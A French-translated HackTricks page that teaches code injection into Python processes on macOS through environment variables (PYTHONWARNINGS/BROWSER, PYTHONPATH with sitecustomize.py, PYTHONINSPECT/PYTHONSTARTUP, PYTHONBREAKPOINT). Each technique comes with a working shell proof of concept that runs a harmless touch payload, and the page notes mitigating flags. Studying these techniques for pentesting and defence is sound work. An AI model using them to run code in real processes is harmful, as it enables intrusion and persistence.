# <span class="translation-source-anchor" id="macos-python-application-injection"></span>Injection d’application macOS via Python

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Via les variables d’environnement `PYTHONWARNINGS` et `BROWSER`

Si un attaquant peut contrôler l’environnement d’un processus Python, la combinaison de `PYTHONWARNINGS` et de `BROWSER` peut déclencher l’exécution de commandes lorsque Python importe le module `antigravity` pendant le traitement d’une option d’avertissement conçue à cet effet. Cette technique repose sur le fait que `antigravity` ouvre une URL à l’aide du module Python `webbrowser`, qui tient compte de la variable d’environnement `BROWSER`.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Via `PYTHONPATH` et `sitecustomize.py`

Au démarrage normal, le module Python `site` ajoute les chemins spécifiques au site, puis tente d’importer un module nommé `sitecustomize`. En plaçant en premier dans `PYTHONPATH` un répertoire lisible par l’attaquant, celui-ci peut, s’il contrôle l’environnement du processus, faire importer une charge utile par Python avant le script cible. L’option `-S` désactive l’initialisation automatique de `site`, tandis que le mode isolé (`-I`) ignore `PYTHONPATH` et implique `-s` et `-E`.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Pour assurer la persistance via un site utilisateur accessible en écriture plutôt qu’au moyen d’un `PYTHONPATH` hérité, consultez les [fichiers de démarrage Python `.pth`, `.start` et `usercustomize`](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Via `PYTHONINSPECT` et `PYTHONSTARTUP` après un script

Avec CPython 3.13 et versions ultérieures, un script lancé avec `PYTHONINSPECT=1` ouvre une session interactive à la fin de son exécution. Si l’entrée standard est un terminal et que PyREPL est disponible, cette session exécute le fichier indiqué par `PYTHONSTARTUP` **après** le script cible et avant l’invite de commande. Un attaquant qui contrôle à la fois les variables héritées et un fichier de démarrage lisible peut donc exécuter du code dans le processus cible sans modifier son script. Il s’agit d’un déclencheur postérieur au script, et non d’un mécanisme de démarrage normal.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Cette chaîne n’exécute pas le fichier de démarrage avec les anciennes versions de CPython, lorsque l’entrée standard n’est pas un terminal ou lorsque `PYTHON_BASIC_REPL` force l’utilisation de l’interpréteur interactif de base. `-E` et `-I` ignorent les variables `PYTHON*`. Vérifiez l’interpréteur utilisé et le contexte du terminal avant de vous fier à cette méthode.<sup>[[3]](#references)[[5]](#references)</sup>

## Via `PYTHONBREAKPOINT`

Depuis Python 3.7 (PEP 553), la fonction intégrée `breakpoint()` importe et appelle la cible désignée par `sys.breakpointhook`, laquelle est définie à partir de la variable d’environnement **`PYTHONBREAKPOINT`** (`package.module.callable`). L’importation du module indiqué et l’appel de la fonction s’exécutent avant l’apparition normale du débogueur ; un attaquant qui contrôle l’environnement d’un processus atteignant un appel à `breakpoint()` (fréquent dans les scripts de maintenance et de débogage, et parfois encore présents dans les chemins d’exécution en production) peut donc exécuter du code.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

Contrairement à `PYTHONWARNINGS`/`PYTHONPATH`, cette méthode nécessite que la cible atteigne effectivement un appel à `breakpoint()`, mais elle fonctionne aussi uniquement grâce aux **effets de bord de l’importation** du module indiqué (pointez vers n’importe quel module importable — par exemple, un module placé en tête de `PYTHONPATH` — dont le code s’exécute au niveau supérieur). La définition de `PYTHONBREAKPOINT=0` désactive entièrement le mécanisme.



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Le piratage avec les variables d’environnement - elttam](https://www.elttam.com/blog/env/)
- [2] [site — Hook de configuration propre au site](https://docs.python.org/3/library/site.html)
- [3] [Ligne de commande et environnement Python](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — Fonction intégrée breakpoint() et PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [Distribution du REPL de l’interpréteur CPython (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [Exécution du fichier de démarrage PyREPL de CPython (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
